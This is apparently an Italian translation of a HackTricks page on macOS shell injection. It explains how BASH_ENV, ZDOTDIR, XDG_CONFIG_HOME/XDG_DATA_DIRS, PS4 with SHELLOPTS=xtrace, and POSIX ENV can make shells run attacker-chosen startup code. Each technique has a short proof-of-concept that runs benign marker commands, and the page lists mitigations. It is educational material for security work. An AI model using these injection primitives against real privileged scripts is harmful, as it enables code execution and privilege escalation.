# <span class="translation-source-anchor" id="macos-shell-applications-injection"></span>Iniezione nelle applicazioni shell di macOS

{{#include ../../../banners/hacktricks-training.md}}

## `BASH_ENV`

Quando Bash si avvia in modalità non interattiva per eseguire uno script o un comando `-c`, espande il valore di `BASH_ENV` e carica il file risultante prima di eseguire il comando richiesto. Bash non usa `PATH` per trovare questo file. Un processo che avvia Bash in modalità non interattiva con variabili d'ambiente controllate da un aggressore può quindi essere indotto a eseguire prima un payload shell leggibile.<sup>[[1]](#references)</sup>

```bash
cat >/tmp/bash-startup-hook.sh <<'EOF'
#!/bin/bash
/usr/bin/touch /tmp/bash-env-executed
EOF

BASH_ENV=/tmp/bash-startup-hook.sh /bin/bash -c '/usr/bin/true'
test -e /tmp/bash-env-executed && echo 'BASH_ENV executed'
```

L'hook viene eseguito solo quando il processo di destinazione avvia effettivamente Bash; `/bin/sh` su un'altra piattaforma o un programma che esegue un comando senza shell non lo onorerà necessariamente. Bash in modalità privilegiata ignora `BASH_ENV`. Quando gli ID utente/gruppo effettivo e reale sono diversi, Bash salta anche i file di avvio e reimposta gli ID effettivi, a meno che non venga specificato `-p`; con `-p`, la modalità privilegiata rimane attiva e `BASH_ENV` continua a essere ignorato.<sup>[[1]](#references)[[2]](#references)</sup>

Su macOS, i job di `launchd` possono definire variabili d'ambiente ereditate o specifiche del job: esamina quindi i plist e i contesti di avvio che alimentano gli script privilegiati. Non fare affidamento solo su SIP per ripulire le variabili dell'interprete: usa un ambiente minimo (`env -i`), annulla esplicitamente `BASH_ENV`, richiama l'interprete previsto tramite percorso assoluto ed evita file di avvio scrivibili.

## zsh `ZDOTDIR`

zsh legge `$ZDOTDIR/.zshenv` per ogni shell normale, comprese quelle non interattive; se `ZDOTDIR` non è impostata, usa `HOME`. Reindirizzare `ZDOTDIR` a una directory scrivibile provoca quindi l'esecuzione del relativo `.zshenv` prima di un comando o script `zsh -c`.<sup>[[3]](#references)</sup>

```bash
mkdir -p /tmp/zsh-startup
echo '/usr/bin/touch /tmp/zshenv-executed' > /tmp/zsh-startup/.zshenv
ZDOTDIR=/tmp/zsh-startup /bin/zsh -c /usr/bin/true
```

`zsh -f` disattiva l'opzione `RCS` e salta questo file di avvio utente. Il file globale `/etc/zshenv` viene comunque letto, quindi deve rimanere affidabile e minimale.

## fish `XDG_CONFIG_HOME`

fish legge `$XDG_CONFIG_HOME/fish/conf.d/*.fish` e `$XDG_CONFIG_HOME/fish/config.fish` all'avvio di ogni shell, non solo di quelle interattive o di login. Inoltre, esegue `fish/vendor_conf.d/*.fish` nelle directory indicate da `XDG_DATA_DIRS`. Un aggressore che controlla una di queste variabili e una directory leggibile può quindi eseguire codice prima di uno script fish o di un comando `-c`.<sup>[[4]](#references)</sup>

```bash
mkdir -p /tmp/fish-startup/fish
echo 'touch /tmp/fish-config-executed' > /tmp/fish-startup/fish/config.fish
XDG_CONFIG_HOME=/tmp/fish-startup fish -c true

# Vendor configuration variant
mkdir -p /tmp/fish-vendor/fish/vendor_conf.d
echo 'touch /tmp/fish-vendor-executed' > /tmp/fish-vendor/fish/vendor_conf.d/10-hook.fish
XDG_DATA_DIRS=/tmp/fish-vendor fish -c true
```

Per un'esecuzione affidabile, usa `fish --no-config` e cancella le variabili di percorso XDG non attendibili.

## bash `PS4` + xtrace (`SHELLOPTS`)

Quando Bash viene eseguito con l'opzione **xtrace** , prima di ogni comando tracciato espande `PS4` e lo stampa. `PS4` viene espansa come un qualsiasi prompt, quindi al suo interno viene eseguita anche una **sostituzione di comando** . Sia il valore di `PS4` **sia** il modo in cui viene attivato xtrace possono provenire esclusivamente dall'ambiente: esportare `SHELLOPTS=xtrace` attiva xtrace per un normale `bash script.sh` (non serve il flag `-x`). In questo modo, qualsiasi script Bash eseguito dalla vittima può diventare un vettore di esecuzione di codice.<sup>[[5]](#references)</sup>

```bash
echo 'x=1; echo done' > /tmp/victim.sh

# Pure environment-variable injection (no -x on the command line)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a maintenance/CI job is run with debugging on
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4` da solo non fa nulla finché xtrace non è attivato (tramite `SHELLOPTS=xtrace`, `set -x` o `bash -x`). Bash ignora `SHELLOPTS` in **modalità privilegiata** (quando gli ID reali ed effettivi differiscono, se non viene gestita l'opzione `-p`); valgono quindi le stesse avvertenze per setuid applicabili a `BASH_ENV`.

## POSIX `ENV`

Le shell in stile POSIX (`/bin/sh`, `dash`, `ksh`) leggono la variabile `ENV`, la espandono e caricano il file risultante all'avvio di una shell **interattiva** . È la controparte POSIX di `BASH_ENV` (che viene eseguito per Bash *non interattivo* ), quindi il controllo di `ENV` esegue codice ogni volta che una vittima avvia una shell interattiva `sh`/`dash`.

```bash
echo 'touch /tmp/env-executed' > /tmp/env-hook.sh
echo 'exit' | ENV=/tmp/env-hook.sh dash -i
test -e /tmp/env-executed && echo 'ENV executed'
```

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [File di avvio di Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files)
- [2] [Invocare Bash](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [3] [File di avvio e chiusura di zsh](https://zsh.sourceforge.io/Doc/Release/Files.html#Startup_002fShutdown-Files)
- [4] [File di configurazione di fish](https://fishshell.com/docs/current/language.html#configuration-files)
- [5] [Variabili di Bash — `PS4` e il builtin Set (`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)

{{#include ../../../banners/hacktricks-training.md}}
